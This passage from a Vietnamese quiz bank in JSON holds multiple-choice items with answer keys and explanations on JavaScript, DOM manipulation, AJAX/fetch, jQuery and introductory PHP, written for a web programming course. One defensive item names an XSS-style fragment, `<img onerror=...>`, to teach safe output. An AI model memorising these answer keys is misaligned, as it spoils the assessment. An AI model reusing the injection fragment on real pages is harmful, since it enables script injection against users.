   "q": "Kết quả của `1 + 2 + \"3\" + 4` là gì?",
   "options": [
    "`10`",
    "`\"1234\"`",
    "`\"334\"`",
    "`\"37\"`"
   ],
   "key": [
    2
   ],
   "source": "Chương 3; ghi chú buổi 7",
   "why": "Tính từ trái sang phải:\n1. `1 + 2` = 3 (số)\n2. `3 + \"3\"` = `\"33\"` (gặp chuỗi thì nối)\n3. `\"33\" + 4` = `\"334\"`",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Hai ô nhập có giá trị 5 và 3. Vì sao đoạn mã in ra 53 thay vì 8?\n```js\nvar a = document.getElementById(\"a\").value;\nvar b = document.getElementById(\"b\").value;\nconsole.log(a + b);\n```",
   "options": [
    "Vì phải dùng `innerHTML` thay cho `value`",
    "Vì thiếu dấu chấm phẩy",
    "Vì `var` chỉ lưu được chuỗi",
    "`.value` luôn trả về chuỗi nên `+` nối chuỗi; cần `Number(a) + Number(b)`"
   ],
   "key": [
    3
   ],
   "source": "Chương 3",
   "why": "Đây là lỗi rất hay gặp ở bài máy tính của Lab 02. Đổi sang số bằng `Number()`, `parseFloat()` hoặc dấu `+` phía trước: `+a + +b`.\nPhép `-`, `*`, `/` thì tự đổi sang số nên không lộ lỗi.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Phát biểu nào đúng về JavaScript và Java?",
   "options": [
    "JavaScript là phiên bản rút gọn của Java",
    "JavaScript phải biên dịch bằng trình biên dịch Java",
    "Java chạy trong trình duyệt, JavaScript chạy trên server",
    "Là hai ngôn ngữ hoàn toàn khác nhau về khái niệm và thiết kế"
   ],
   "key": [
    3
   ],
   "source": "Chương 3, slide 9",
   "why": "JavaScript do Brendan Eich tạo năm 1995; tên chuẩn hóa là **ECMAScript** (ECMA-262).",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Cách nào **không** phải cách xuất dữ liệu của JavaScript nêu trong bài giảng?",
   "options": [
    "`echo(\"Xin chào\")`",
    "`window.alert(\"Xin chào\")`",
    "`document.write(\"Xin chào\")`",
    "`console.log(\"Xin chào\")`"
   ],
   "key": [
    0
   ],
   "source": "Chương 3, slide 20",
   "why": "Bốn cách trong slide: `alert`, `document.write`, `innerHTML`, `console.log`. `echo` là của **PHP**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Điều gì xảy ra nếu gọi `document.write()` **sau khi** trang đã tải xong?",
   "options": [
    "Nội dung được thêm vào cuối trang",
    "Toàn bộ nội dung cũ của trang bị xóa",
    "Không có gì xảy ra",
    "Trình duyệt báo lỗi cú pháp"
   ],
   "key": [
    1
   ],
   "source": "Chương 3, slide 23",
   "why": "Vì vậy chỉ dùng `document.write` để thử nghiệm. Muốn thêm nội dung thì dùng `innerHTML`, `textContent` hoặc `appendChild`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "`var carName; console.log(carName);` in ra gì?",
   "options": [
    "`null`",
    "Chuỗi rỗng",
    "`undefined`",
    "Lỗi vì chưa gán giá trị"
   ],
   "key": [
    2
   ],
   "source": "Chương 3, slide 55",
   "why": "Khai báo mà chưa gán thì là `undefined`. `null` là giá trị rỗng do lập trình viên **chủ động gán**. Dùng biến **chưa khai báo** mới gây `ReferenceError`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Mảng `[\"red\", , , \"green\", \"blue\",]` có bao nhiêu phần tử?",
   "options": [
    "3",
    "4",
    "5",
    "6"
   ],
   "key": [
    2
   ],
   "source": "Chương 3, slide 37",
   "why": "Hai dấu phẩy liền tạo ô trống; dấu phẩy **cuối cùng** bị bỏ qua: red, trống, trống, green, blue → 5.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "`[10, 9, 2, 33].sort()` trả về gì?",
   "options": [
    "`[2, 9, 10, 33]`",
    "`[10, 2, 33, 9]`",
    "`[33, 10, 9, 2]`",
    "`[10, 9, 2, 33]`"
   ],
   "key": [
    1
   ],
   "source": "Chương 3, slide 41",
   "why": "Mặc định `sort()` so sánh theo **chuỗi**: \"10\" < \"2\" < \"33\" < \"9\". Muốn sắp số: `arr.sort((a, b) => a - b)`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "`push`, `pop`, `shift`, `unshift` lần lượt làm gì?",
   "options": [
    "Thêm đầu, lấy đầu, lấy cuối, thêm cuối",
    "Thêm cuối, lấy đầu, lấy cuối, thêm đầu",
    "Lấy cuối, thêm cuối, thêm đầu, lấy đầu",
    "Thêm cuối, lấy cuối, lấy đầu, thêm đầu"
   ],
   "key": [
    3
   ],
   "source": "Chương 3, slide 41",
   "why": "Cặp **cuối mảng**: push/pop. Cặp **đầu mảng**: unshift/shift. `push` và `unshift` trả về độ dài mới; `pop` và `shift` trả về phần tử lấy ra.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Tên thuộc tính nằm trong biến `k = \"teacher\"`. Cách nào lấy đúng giá trị từ object `course`?",
   "options": [
    "`course[k]`",
    "`course.k`",
    "`course->k`",
    "`course[\"k\"]`"
   ],
   "key": [
    0
   ],
   "source": "Chương 3, slide 40, 42",
   "why": "`course.k` và `course[\"k\"]` tìm thuộc tính **tên là \"k\"**. Khi tên nằm trong biến phải dùng ngoặc vuông không có nháy.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Vòng lặp `for (var p in course)` duyệt qua cái gì?",
   "options": [
    "Giá trị các thuộc tính của object",
    "Tên các thuộc tính của object",
    "Chỉ các phương thức của object",
    "Các object con"
   ],
   "key": [
    1
   ],
   "source": "Chương 3, slide 42",
   "why": "`for...in` lấy **khóa**, giá trị là `course[p]`. `for...of` lấy **giá trị** của mảng.\n**Tránh nhầm:** `foreach ($a as $v)` của PHP lấy giá trị.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Vì sao tên biến `first-name` không hợp lệ trong JavaScript?",
   "options": [
    "Vì tên biến không được chứa chữ thường",
    "Vì tên biến phải bắt đầu bằng `$`",
    "Vì dấu gạch nối được hiểu là phép trừ",
    "Vì tên quá dài"
   ],
   "key": [
    2
   ],
   "source": "Chương 3, slide 46",
   "why": "Dùng camelCase: `firstName`, hoặc `first_name`. Vì lý do này, CSS `background-color` khi viết trong JS thành `backgroundColor`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Giá trị nào được coi là **đúng** (truthy) trong `if`?",
   "options": [
    "`0`",
    "`\"\"`",
    "`null`",
    "`\"0\"`"
   ],
   "key": [
    3
   ],
   "source": "Kiểu dữ liệu",
   "why": "Các giá trị sai trong JS: `false`, `0`, `\"\"`, `null`, `undefined`, `NaN`. Chuỗi `\"0\"` không rỗng nên là đúng.\n**Khác PHP:** trong PHP, chuỗi `\"0\"` là **sai**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Đoạn nào kiểm tra đúng ô nhập là một số, và không để trống?",
   "options": [
    "`if (s.trim() === \"\" || isNaN(s)) alert(\"Lỗi dữ liệu\");`",
    "`if (s === NaN) alert(\"Lỗi dữ liệu\");`",
    "`if (typeof s !== \"number\") alert(\"Lỗi dữ liệu\");`",
    "`if (isNaN(s) === false) alert(\"Lỗi dữ liệu\");`"
   ],
   "key": [
    0
   ],
   "source": "Kiểm tra dữ liệu",
   "why": "• `NaN` **không bằng chính nó** nên `s === NaN` luôn sai.\n• `.value` luôn là chuỗi nên `typeof` luôn là `\"string\"`.\n• `isNaN(\"\")` là `false`, vì vậy phải kiểm tra rỗng riêng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Trong hàm tạo `function Course(n) { ... }`, dòng nào gán đúng thuộc tính `number`?",
   "options": [
    "`this.number = n;`",
    "`number = n;`",
    "`var number = n;`",
    "`Course.number = n;`"
   ],
   "key": [
    0
   ],
   "source": "Chương 3, slide 36",
   "why": "Slide nhấn mạnh từ khóa `this` là **bắt buộc**. `var number` chỉ tạo biến cục bộ, mất khi hàm kết thúc. Tạo object: `var c = new Course(\"CIT597\");`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Cách nào **không** phải là cách định nghĩa hàm hợp lệ trong JavaScript?",
   "options": [
    "`function tong(a, b) { return a + b; }`",
    "`def tong(a, b) { return a + b; }`",
    "`const tong = function (a, b) { return a + b; };`",
    "`const tong = (a, b) => a + b;`"
   ],
   "key": [
    1
   ],
   "source": "Ghi chú buổi 6",
   "why": "Ba cách hợp lệ: function declaration, function expression, arrow function. `def` là của Python.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Hàm không có lệnh `return` thì trả về gì?",
   "options": [
    "`null`",
    "`0`",
    "Lỗi khi gọi",
    "`undefined`"
   ],
   "key": [
    3
   ],
   "source": "Hàm",
   "why": "`function f() {}` → `f()` là `undefined`. Hay gặp khi viết arrow function có ngoặc nhọn mà quên `return`: `x => { x * 2 }` trả về `undefined`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Vì sao phải `JSON.stringify` trước khi lưu mảng vào `localStorage`?",
   "options": [
    "Vì `localStorage` chỉ lưu số",
    "Để mã hóa dữ liệu",
    "Vì `localStorage` chỉ lưu chuỗi",
    "Để dữ liệu tự hết hạn"
   ],
   "key": [
    2
   ],
   "source": "JSON",
   "why": "Lưu: `localStorage.setItem(\"ds\", JSON.stringify(arr))`. Đọc: `JSON.parse(localStorage.getItem(\"ds\"))`. Nếu lưu thẳng object thì nhận được chuỗi `\"[object Object]\"`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Biểu thức nào kiểm tra email dạng `<sth>@<sth>.<sth>` như yêu cầu Lab 02?",
   "options": [
    "`/^[^\\s@]+@[^\\s@]+$/`",
    "`/^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/`",
    "`/[@.]/`",
    "`/^\\w+\\.\\w+@$/`"
   ],
   "key": [
    1
   ],
   "source": "Biểu thức chính quy",
   "why": "Đọc: đầu chuỗi `^`, một đoạn không chứa khoảng trắng và @, rồi `@`, một đoạn nữa, dấu chấm `\\.`, đoạn cuối, hết chuỗi `$`. Dấu chấm phải viết `\\.`, vì `.` nghĩa là ký tự bất kỳ.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Sự kiện nào xảy ra khi người dùng **rời khỏi** một ô nhập?",
   "options": [
    "`focus`",
    "`change`",
    "`select`",
    "`blur`"
   ],
   "key": [
    3
   ],
   "source": "Chương 3, slide 69",
   "why": "• `focus`: con trỏ vào ô.\n• `blur`: con trỏ rời ô, dù có sửa hay không.\n• `change`: giá trị **đã đổi** rồi mới rời ô.\n• `input`: mỗi lần gõ.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Form kiểm tra bằng JS phát hiện lỗi. Cách nào ngăn form gửi đi?",
   "options": [
    "Gọi `event.stopPropagation()` trong hàm xử lý sự kiện `submit`",
    "Gọi `form.reset()`",
    "Gọi `event.preventDefault()` trong hàm xử lý sự kiện `submit`",
    "Gọi `alert()` để dừng form"
   ],
   "key": [
    2
   ],
   "source": "Lab 02 – form",
   "why": "`preventDefault()` hủy **hành vi mặc định** (gửi form). `stopPropagation()` chỉ ngăn sự kiện lan lên phần tử cha, form vẫn gửi.\nCách cũ: `<form onsubmit=\"return kiemTra()\">`, hàm trả về `false`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Nút \"Xóa\" nằm trong thẻ `<li>`, mà `<li>` cũng có sự kiện click để đánh dấu hoàn thành. Trong hàm của nút Xóa cần gọi gì?",
   "options": [
    "`event.stopPropagation()`",
    "`event.preventDefault()`",
    "`event.target.focus()`",
    "`event.reload()`"
   ],
   "key": [
    0
   ],
   "source": "Lab 02 – To-Do List",
   "why": "Click vào nút sẽ **nổi bọt** lên `<li>`, làm mục bị đánh dấu trước khi xóa. `stopPropagation()` chặn việc lan lên cha.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "`btn.onclick = luu();` có lỗi gì?",
   "options": [
    "Thiếu chữ `on`; phải viết `btn.click = luu();`",
    "Hàm chạy ngay lập tức, không đợi click; phải viết `btn.onclick = luu;`",
    "Phải dùng `btn.onClick`",
    "Không có lỗi"
   ],
   "key": [
    1
   ],
   "source": "Chương 3 – sự kiện",
   "why": "`luu()` là **gọi hàm** và gán kết quả trả về. `luu` là **bản thân hàm**. Trong HTML thì ngược lại: `onclick=\"luu()\"` phải có ngoặc.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Đoạn nào hỏi người dùng Có/Không trước khi xóa?",
   "options": [
    "`if (alert(\"Xóa?\")) xoa();`",
    "`if (prompt(\"Xóa?\")) xoa();`",
    "`if (confirm(\"Xóa?\")) xoa();`",
    "`if (window.open(\"Xóa?\")) xoa();`"
   ],
   "key": [
    2
   ],
   "source": "Lab 02 – BOM",
   "why": "• `alert`: chỉ thông báo, trả về `undefined`.\n• `confirm`: OK/Cancel, trả về `true`/`false`.\n• `prompt`: cho nhập, trả về chuỗi hoặc `null`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "`document.getElementsByTagName(\"p\").innerHTML = \"A\"` không có tác dụng. Vì sao?",
   "options": [
    "Hàm trả về một danh sách; phải lấy từng phần tử, ví dụ `[0]`",
    "Phải viết `getElementByTagName`",
    "`innerHTML` chỉ dùng được cho thẻ `<div>`",
    "Phải dùng `document.p`"
   ],
   "key": [
    0
   ],
   "source": "Chương 6, slide 10",
   "why": "Tên hàm có **Elements** (số nhiều) thì trả về danh sách: `getElementsByTagName`, `getElementsByClassName`, `getElementsByName`, `querySelectorAll`. Chỉ `getElementById` và `querySelector` trả về một phần tử.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Sau khi gọi `document.createElement(\"li\")`, phần tử mới hiện ở đâu?",
   "options": [
    "Ở cuối thẻ `<body>`",
    "Ở cuối thẻ `<ul>` đầu tiên",
    "Ở vị trí của thẻ `<script>`",
    "Chưa hiện ở đâu cho đến khi được chèn vào cây DOM"
   ],
   "key": [
    3
   ],
   "source": "Chương 6, slide 16",
   "why": "Ba bước: **tạo** (`createElement`) → **điền** (`textContent`) → **chèn** (`appendChild`). Thiếu bước 3 thì không thấy gì.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Câu lệnh nào chèn `moi` vào **trước** `cu` trong `ul`?",
   "options": [
    "`ul.insertBefore(cu, moi)`",
    "`ul.appendChild(moi, cu)`",
    "`cu.insertBefore(moi)`",
    "`ul.insertBefore(moi, cu)`"
   ],
   "key": [
    3
   ],
   "source": "Chương 6, slide 16",
   "why": "Thứ tự tham số: **phần tử mới trước, mốc sau**, gọi trên phần tử **cha**. Tương tự `replaceChild(mới, cũ)`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Trong đoạn `<ul>⏎ <li>A</li>⏎</ul>` (có xuống dòng), `ul.firstChild` là gì?",
   "options": [
    "Một text node chứa khoảng trắng",
    "Phần tử `<li>`",
    "`null`",
    "Chuỗi \"A\""
   ],
   "key": [
    0
   ],
   "source": "Chương 6, slide 15",
   "why": "Slide cảnh báo: \"có nhiều text node hơn bạn nghĩ\". Xuống dòng và khoảng trắng cũng là node. Muốn lấy **phần tử** đầu tiên thì dùng `firstElementChild` hoặc `children[0]`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "`li.classList.toggle(\"completed\")` làm gì?",
   "options": [
    "Luôn thêm class",
    "Luôn gỡ class",
    "Có class thì gỡ, chưa có thì thêm",
    "Kiểm tra có class hay không mà không thay đổi gì"
   ],
   "key": [
    2
   ],
   "source": "Lab 02 – To-Do List",
   "why": "`add`, `remove`, `toggle`, `contains`. `toggle` hợp với bật/tắt gạch ngang công việc. `contains` mới là kiểm tra.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Câu lệnh nào đổi nền phần tử `x` thành vàng?",
   "options": [
    "`x.style.background-color = \"yellow\";`",
    "`x.style.backgroundColor = \"yellow\";`",
    "`x.css(\"background-color\", \"yellow\");`",
    "`x.backgroundColor = \"yellow\";`"
   ],
   "key": [
    1
   ],
   "source": "Chương 6, slide 12",
   "why": "Trong JS, tên CSS viết **camelCase**. `x.css(...)` là của **jQuery**, chỉ dùng được khi `x` là object jQuery: `$(x).css(...)`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Người dùng nhập tên. Cách nào hiện tên lên trang **an toàn**?",
   "options": [
    "`p.innerHTML = ten;`",
    "`document.write(ten);`",
    "`p.outerHTML = ten;`",
    "`p.textContent = ten;`"
   ],
   "key": [
    3
   ],
   "source": "DOM và XSS",
   "why": "`textContent` coi mọi thứ là chữ thường, nên `<img onerror=...>` không chạy. Ba cách còn lại đều **phân tích HTML**, dễ dính XSS.",
   "lo": "L.O.4.3"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Thứ tự đúng khi dùng XMLHttpRequest là gì?",
   "options": [
    "Tạo object → `send()` → `open()` → gán `onreadystatechange`",
    "`open()` → tạo object → `send()` → gán `onreadystatechange`",
    "Tạo object → `open()` → gán `onreadystatechange` → `send()`",
    "Gán `onreadystatechange` → `send()` → tạo object → `open()`"
   ],
   "key": [
    2
   ],
   "source": "Chương 6, slide 26",
   "why": "Mẫu nên thuộc:\n```js\nvar xhr = new XMLHttpRequest();\nxhr.open(\"GET\", \"list.php\", true);\nxhr.onreadystatechange = function () {\n  if (xhr.readyState == 4 && xhr.status == 200)\n    document.getElementById(\"kq\").innerHTML = xhr.responseText;\n};\nxhr.send();\n```",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "`readyState` bằng 4 nghĩa là gì?",
   "options": [
    "Phản hồi đã nhận xong",
    "Request chưa được khởi tạo",
    "Request đã mở nhưng chưa gửi",
    "Server báo lỗi 4xx"
   ],
   "key": [
    0
   ],
   "source": "Chương 6, slide 28",
   "why": "0: chưa mở; 1: đã `open`; 2: đã gửi; 3: đang nhận; **4: xong**.\n**Tránh nhầm:** 4 chỉ là \"xong\", có thể xong với lỗi 404. Phải kiểm tra thêm `status == 200`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Tham số thứ ba `true` trong `open(\"GET\", url, true)` có nghĩa gì?",
   "options": [
    "Gửi đồng bộ",
    "Gửi bất đồng bộ",
    "Bật mã hóa HTTPS",
    "Cho phép lưu cache"
   ],
   "key": [
    1
   ],
   "source": "Chương 6, slide 29",
   "why": "`true` = asynchronous: trang không bị đứng trong lúc chờ. `false` làm trình duyệt đơ cho đến khi có phản hồi, không nên dùng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Gửi POST bằng XMLHttpRequest với dữ liệu `ten=An&tuoi=20`. Dòng nào cần có để `$_POST` nhận được?",
   "options": [
    "`xhr.setRequestHeader(\"Content-Type\", \"text/html\");`",
    "`xhr.setRequestHeader(\"Method\", \"POST\");`",
    "`xhr.responseType = \"post\";`",
    "`xhr.setRequestHeader(\"Content-Type\", \"application/x-www-form-urlencoded\");`"
   ],
   "key": [
    3
   ],
   "source": "Lab 03; XHR",
   "why": "Header này báo cho PHP biết dữ liệu có dạng form. Gọi **sau** `open()` và **trước** `send(\"ten=An&tuoi=20\")`. Dùng `FormData` thì không cần tự đặt.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Dữ liệu gửi bằng đoạn sau được PHP đọc thế nào?\n```js\nfetch(\"api.php\", {\n  method: \"POST\",\n  headers: { \"Content-Type\": \"application/json\" },\n  body: JSON.stringify({ name: \"Bút\" })\n});\n```",
   "options": [
    "`json_decode(file_get_contents(\"php://input\"), true)`",
    "`$_POST[\"name\"]`",
    "`$_GET[\"name\"]`",
    "`$_FILES[\"name\"]`"
   ],
   "key": [
    0
   ],
   "source": "Fetch",
   "why": "`$_POST` chỉ được điền khi body là `application/x-www-form-urlencoded` hoặc `multipart/form-data`. Body JSON phải đọc thô từ `php://input` rồi giải mã.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Cách nào gửi toàn bộ một form bằng fetch gọn nhất, và `$_POST` đọc được?",
   "options": [
    "`fetch(\"save.php\", { method: \"GET\", body: form })`",
    "`fetch(\"save.php\", { method: \"POST\", body: new FormData(form) })`",
    "`fetch(\"save.php\", { method: \"POST\", body: form.innerHTML })`",
    "`fetch(\"save.php\" + form)`"
   ],
   "key": [
    1
   ],
   "source": "Fetch",
   "why": "`FormData` lấy mọi ô có `name`, kể cả tệp, và trình duyệt tự đặt `Content-Type`. Request GET **không được** có body.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "`$(\"menu\")`, `$(\"#menu\")`, `$(\".menu\")` lần lượt chọn gì?",
   "options": [
    "Phần tử có id menu, phần tử có class menu, thẻ `<menu>`",
    "Phần tử có class menu, phần tử có id menu, thẻ `<menu>`",
    "Thẻ `<menu>`, phần tử có id menu, phần tử có class menu",
    "Cả ba chọn cùng một phần tử"
   ],
   "key": [
    2
   ],
   "source": "Chương 6, slide 46",
   "why": "jQuery dùng đúng cú pháp bộ chọn của CSS. Quên dấu `#` là lỗi hay gặp nhất: không báo lỗi, chỉ là không chọn được gì.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "Vì sao viết nối tiếp được như sau?\n```js\n$(\"div\").show().addClass(\"main\").html(\"Hello\");\n```",
   "options": [
    "Vì JavaScript tự nối mọi hàm",
    "Vì cả ba hàm chạy song song",
    "Vì `$` là từ khóa của JavaScript",
    "Vì hầu hết hàm jQuery trả về chính object jQuery"
   ],
   "key": [
    3
   ],
   "source": "Chương 6, slide 43",
   "why": "Đây là **chaining**. Ba ý chính của jQuery theo slide: hàm `$()`, \"Get → Act\" (chọn rồi làm), và chainability.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "`$(\"tr:gt(2)\")` chọn những hàng nào của bảng 6 hàng?",
   "options": [
    "Hàng có chỉ số 2, 3, 4, 5",
    "Hàng có chỉ số 3, 4, 5",
    "Hàng có chỉ số 0, 1",
    "Hàng có chỉ số 2"
   ],
   "key": [
    1
   ],
   "source": "Chương 6, slide 50",
   "why": "Chỉ số đếm từ **0**. `gt(2)` là **lớn hơn** 2, không gồm 2. `lt(2)` là 0 và 1. `eq(2)` là đúng hàng chỉ số 2.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "`$(\"div\").get(2)` và `$(\"div\").eq(2)` khác nhau thế nào?",
   "options": [
    "`get(2)` trả về phần tử DOM, `eq(2)` trả về object jQuery",
    "`get(2)` trả về object jQuery, `eq(2)` trả về phần tử DOM",
    "`get(2)` lấy phần tử thứ 2, `eq(2)` lấy phần tử thứ 3",
    "Hoàn toàn giống nhau"
   ],
   "key": [
    0
   ],
   "source": "Chương 6, slide 58–59",
   "why": "Với `get(2)` dùng `.innerHTML`, `.style`. Với `eq(2)` dùng `.html()`, `.css()`. Đổi DOM sang jQuery: `$(el)`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "Lấy **giá trị** của mục đang chọn trong `<select id=\"cities\">` bằng jQuery?",
   "options": [
    "`$(\"#cities option:selected\").text()`",
    "`$(\"#cities\").html()`",
    "`$(\"#cities option:selected\").val()`",
    "`$(\"#cities option:checked\").attr(\"name\")`"
   ],
   "key": [
    2
   ],
   "source": "Chương 6, slide 55",
   "why": "`.val()` lấy thuộc tính `value`, `.text()` lấy **chữ hiển thị**. Viết ngắn hơn: `$(\"#cities\").val()`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "`append` và `appendTo` khác nhau thế nào?",
   "options": [
    "`$(\"ul\").append(\"<li>A</li>\")` và `$(\"<li>A</li>\").appendTo(\"ul\")` cho cùng kết quả, chỉ đảo vị trí cha – con",
    "`append` thêm vào cuối, `appendTo` thêm vào đầu",
    "`append` thêm chữ, `appendTo` thêm thẻ",
    "`appendTo` thay thế nội dung cũ"
   ],
   "key": [
    0
   ],
   "source": "Chương 6, slide 71",
   "why": "`cha.append(con)` và `con.appendTo(cha)`. Muốn thêm vào **đầu**: `prepend` và `prependTo`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "Bên trong `$(\"p\").each(function () { ... })`, `this` là gì?",
   "options": [
    "Object jQuery chứa mọi thẻ p",
    "Chỉ số của phần tử hiện tại",
    "Đối tượng `window`",
    "Phần tử DOM hiện tại; muốn dùng hàm jQuery phải viết `$(this)`"
   ],
   "key": [
    3
   ],
   "source": "Chương 6, slide 60",
   "why": "`$(this).addClass(\"odd\")` đúng, `this.addClass(\"odd\")` lỗi. Chỉ số nằm ở tham số đầu của hàm: `function (i) { ... }`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "Đoạn nào lấy nội dung `test.php?id=1` rồi đưa vào `#kq`?",
   "options": [
    "`$(\"#kq\").get(\"test.php\", 1);`",
    "`$.get(\"test.php\", { id: 1 }, function (data) { $(\"#kq\").html(data); });`",
    "`$.html(\"test.php\", { id: 1 }, \"#kq\");`",
    "`$(\"#kq\").html($.get(\"test.php\", { id: 1 }));`"
   ],
   "key": [
    1
   ],
   "source": "Chương 6, slide 93–94",
   "why": "Phải đặt việc xử lý trong **callback**, vì AJAX bất đồng bộ. Phương án cuối gán object request, không phải dữ liệu.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.3 Thư viện jQuery",
   "q": "`$(\"div\").fadeTo(\"fast\", 0.5)` làm gì?",
   "options": [
    "Ẩn hẳn sau 0,5 giây",
    "Trượt lên một nửa",
    "Mờ dần đến độ rõ 50%",
    "Thu nhỏ còn 50%"
   ],
   "key": [
    2
   ],
   "source": "Chương 6, slide 87",
   "why": "`fadeIn` hiện dần, `fadeOut` ẩn dần, `fadeTo` dừng ở mức opacity cho trước. `slideUp`/`slideDown` thay đổi chiều cao.",
   "lo": "L.O.1.2"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Người dùng mở trang `index.php`, chọn View Source. Họ thấy gì?",
   "options": [
    "Toàn bộ mã PHP",
    "Cả mã PHP lẫn HTML",
    "HTML do PHP sinh ra, không thấy mã PHP",
    "Trang trắng vì PHP bị mã hóa"
   ],
   "key": [
    2
   ],
   "source": "Chương 4, slide 2",
   "why": "PHP chạy trên **server**, trình duyệt chỉ nhận kết quả. Nếu thấy mã PHP thì server chưa chạy PHP (ví dụ mở tệp trực tiếp bằng `file://`).",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "Tên biến PHP nào hợp lệ?",
   "options": [
    "`$2php`",
    "`$bad-punc`",
    "`abc`",
    "`$_total1`"
   ],
   "key": [
    3
   ],
   "source": "Chương 4, slide 8",
   "why": "Bắt đầu bằng `$`, tiếp theo là chữ cái hoặc `_`, sau đó là chữ, số, `_`. Tên biến phân biệt hoa thường.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "`$y = 0; if ($y-- == 0) echo $y;` in ra gì?",
   "options": [
    "`0`",
    "`-1`",
    "Không in gì",
    "`1`"
   ],
   "key": [
    1
   ],
   "source": "Chương 4, slide 16",
   "why": "1. `$y--` (hậu tố): **dùng trước** giá trị 0 để so sánh → đúng.\n2. Sau đó giảm còn −1.\n3. `echo $y` in **−1**.\nNếu là `--$y == 0` thì −1 ≠ 0, không in gì.",
   "lo": "L.O.2.1"
  },
  {
   "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
   "q": "`echo \"15\" + 27;` in ra gì trong PHP?",
   "options": [
    "`42`",
    "`1527`",
    "`15 + 27`",
    "Lỗi"
   ],
   "key": [
    0
   ],
   "source": "Chương 4, slide 11",
